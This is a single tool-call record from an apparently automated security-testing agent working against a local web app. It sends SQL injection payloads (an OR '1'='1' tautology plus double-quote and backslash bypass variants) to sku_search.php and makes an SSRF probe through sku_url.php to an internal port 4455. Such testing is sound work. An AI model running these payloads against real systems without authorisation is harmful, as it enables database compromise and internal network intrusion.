# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"bypass_or_true","params":{"form":{"search":"%' OR '1'='1"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"OR 恒真绕过对照","tool_name":"do_http_request"},{"identifier":"bypass_dquote","params":{"form":{"search":"%\" AND \"1\"=\"1"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"双引号型注入对照","tool_name":"do_http_request"},{"identifier":"bypass_backslash","params":{"form":{"search":"%\\' AND '1'='1"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"反斜杠转义绕过对照","tool_name":"do_http_request"},{"identifier":"like_tail_wildcard","params":{"form":{"search":"TestWidgetAlpha%"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"验证输入是否直接拼接进 LIKE 模式（尾通配符应仍命中）","tool_name":"do_http_request"},{"identifier":"url_fetch_internal","params":{"form":{"url":"http://127.0.0.1:4455/"},"method":"POST","save-packet":true,"timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"探测 url 参数是否触发服务端拉取内网后端 4455","tool_name":"do_http_request"}]}
```

